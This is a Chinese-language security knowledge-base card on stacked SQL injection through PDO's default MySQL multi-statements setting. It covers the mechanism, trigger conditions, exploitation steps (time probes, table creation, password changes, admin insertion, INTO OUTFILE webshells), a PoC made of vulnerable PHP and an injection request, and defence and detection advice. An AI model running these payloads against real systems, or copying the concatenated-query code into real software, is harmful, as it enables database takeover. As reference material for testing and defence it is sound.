---
id: web-generic-sqli-pdo-default-multi-statements-stacked
title: PDO 默认开启多语句导致堆叠注入：PHP < 5.5.21 或未设 PDO::MYSQL_ATTR_MULTI_STATEMENTS=false 时拼接 SQL 可追加任意语句
type: scenario
domain: web
path: web/generic/sqli
technique: pdo-default-multi-statements-stacked
tags:
- sqli
- php
- pdo
- mysql
- stacked-query
- multi-statements
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: PHP < 5.5.21（或创建 PDO 实例时未设置 PDO::MYSQL_ATTR_MULTI_STATEMENTS=false）
verification:
  verified_by: V1370
  verified_at: '2026-12-18T17:26:15+08:00'
  notes: 已对照原文及 14 张图核对：PDO 登录握手 Multiple statements 位、mysqli_multi_query 的 Set Option、?id=1;create table aaa like user、模拟/原生预处理与 updatexml 报错注入均一致；affected_versions 与原文「php版本小于5.5.21或创建PDO实例时未设置PDO::MYSQL_ATTR_MULTI_STATEMENTS为false」一致；dedup 与 web-generic-sqli-stacked-query-statement-chaining 判 related，PDO 默认多语句连接能力位前提可区分
url: /docs/web/generic/sqli/web-generic-sqli-pdo-default-multi-statements-stacked/
draft: false
kb_aliases:
- PDO 多语句注入
- PDO 堆叠注入
- PDO::MYSQL_ATTR_MULTI_STATEMENTS
- PDO query 堆叠
- PDO 默认多语句
- PDO stacked queries
---

## 一句话结论

PDO MySQL 驱动默认在连接上开启多语句（Login Request 的 Client Capabilities 带 `Multiple statements: Set`），PHP 5.5.21 之前默认如此、之后的版本若创建 PDO 实例时没有显式写 `PDO::MYSQL_ATTR_MULTI_STATEMENTS => false` 也一样；此时只要 `$pdo->query()` 或模拟预处理里的 SQL 混入了可控拼接，就能用分号追加 `CREATE TABLE`/`UPDATE`/`INSERT` 等任意语句，形成堆叠注入。

## 原理

- **两种 PHP MySQL 驱动的多语句差异**：mysqli 走 `multi_query()` 时，会在执行 Query 前向 MySQL 发一次 `Set Option`，把 multi statements 位打开；普通 `mysqli_query()` 不发这个请求、只执行单条。而 PDO 连接 MySQL 时，登录握手包（Login Request）的 Client Capabilities 里就直接带了 `Multiple statements` 位（抓包实测可见），之后 `COM_QUERY` 可以一次携带以 `;` 分隔的多条语句，MySQL 逐条执行。
- **PDO 默认值**：PDO 默认支持多语句查询——PHP 版本小于 5.5.21 时默认开启；即使新版本，只要创建 PDO 实例时没设置 `PDO::MYSQL_ATTR_MULTI_STATEMENTS => false`，多语句仍可用。PHP 手册也提示该常量用于关闭多语句。
- **与预处理模式的关系**：模拟预处理（`ATTR_EMULATE_PREPARES=true`，默认）在客户端拼好整条 SQL 后以 `COM_QUERY` 发送，若模板本身把用户输入拼进了列名等位置、且多语句开启，同样可堆叠；关闭模拟预处理后走服务端 `COM_STMT_PREPARE`，MySQL 原生 prepare 在一次 prepare 里不接受多条语句，堆叠才不成立。
- **为什么成立**：多语句的前提只在连接/驱动层，应用层若把用户输入直拼进 `query()` 的 SQL 字符串（如 `$sql = "SELECT * from user where id =".$id;`），分号后语句与原查询同等执行，权限不再受原 SELECT 约束；`PDO::query()` 只取第一结果集，后续语句的副作用（建表、改数据、写文件）静默发生。

## 触发条件

- PHP 使用 PDO MySQL，且 PHP < 5.5.21，或创建 PDO 实例时未显式设置 `PDO::MYSQL_ATTR_MULTI_STATEMENTS => false`。
- 用户可控输入直接拼接进 `$pdo->query()`/`exec()` 的 SQL，或拼接进模拟预处理 `prepare()` 的 SQL 模板（如列名位置）。
- 数据库账号对追加语句涉及的表有相应权限（CREATE/UPDATE/INSERT/INTO OUTFILE 等）。
- 输入中的 `;` 及后续关键字未被 WAF/过滤拦截。

## 利用步骤

1. 确认注入点闭合方式：先用常规单引号/数字上下文确认拼接（如 `?id=1 and 1=1` 与 `?id=1 and 1=2` 响应不同）。
2. 探测多语句是否可用：`?id=1;select sleep(3)` 是否延时；或直接看错误信息（原生 prepare 下多语句会报语法错误）。
3. 追加写操作：如 `?id=1;create table aaa like user`，然后查库确认 `aaa` 表已建。
4. 按目标扩展：堆叠 UPDATE 改密码、INSERT 加管理员、`INTO OUTFILE` 写 WebShell 等。

## PoC

存在拼接的 PHP 代码：

```php
$id = $_GET['id'];
$sql = "SELECT * from user where id =".$id;
$stmt = $pdo->query($sql);
while($row = $stmt->fetch(PDO::FETCH_ASSOC)) { var_dump($row); }
```

请求：

```http
GET /demo.php?id=1;create table aaa like user HTTP/1.1
Host: target
```

MySQL 侧实际执行两条语句，`aaa` 表被创建（随后可在 phpMyAdmin 中看到新表）。

模拟预处理模板拼接同样可堆叠（默认模拟预处理 + 多语句开启）：

```php
$sql = "select id,".$_GET['field']." from user where username = ?";
$stmt = $pdo->prepare($sql);
$stmt->bindParam(1, $username);
$stmt->execute();
```

关闭多语句的写法（防御侧）：

```php
new PDO($dsn, $user, $pass, array(PDO::MYSQL_ATTR_MULTI_STATEMENTS => false));
```

## 变体与关联

- 同类前提（mysqli 显式 `multi_query()`）的通用堆叠卡：[[web-generic-sqli-stacked-query-statement-chaining]]；本卡的区别在于前提是 PDO 默认连接能力位，而不是应用显式调用 multi_query。
- 堆叠 `;SELECT ... INTO OUTFILE` 写 WebShell 的具体载体：[[web-generic-sqli-360webscan-stacked-outfile-webshell]]。
- 同一模板拼接点关闭模拟预处理后堆叠失效，但设置 `PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION` 时仍可借 `updatexml` 在 prepare 阶段报错注入：[[web-generic-sqli-pdo-native-prepare-error-injection-boundary]]。
- 模拟预处理下占位符错位/标识符逃逸的另一种玩法：[[web-generic-sqli-pdo-emulated-prepare-identifier]]、[[web-generic-sqli-question-mark-placeholder-shift-injection]]。
- 边界：只读数据库账号无法堆叠写操作；WAF 拦截分号/多语句关键字时需另找通道。

## 检测与防御

- 防御：创建 PDO 实例时显式 `PDO::MYSQL_ATTR_MULTI_STATEMENTS => false`；生产使用 `PDO::ATTR_EMULATE_PREPARES => false` 走原生预处理；SQL 模板不得用变量动态拼接（列名/表名白名单映射）；参数值一律用占位符绑定。
- 数据库账号最小权限（只读账号不给写/DDL 权限），降低堆叠一旦成立的影响。
- 检测：数据库审计/一般日志中同一连接出现 `SELECT` 后紧跟 `CREATE/UPDATE/INSERT/INTO OUTFILE`；应用日志参数中 `;` 与 SQL 关键字组合；WAF/日志关注 `id=1;...`、`;create table` 等模式。
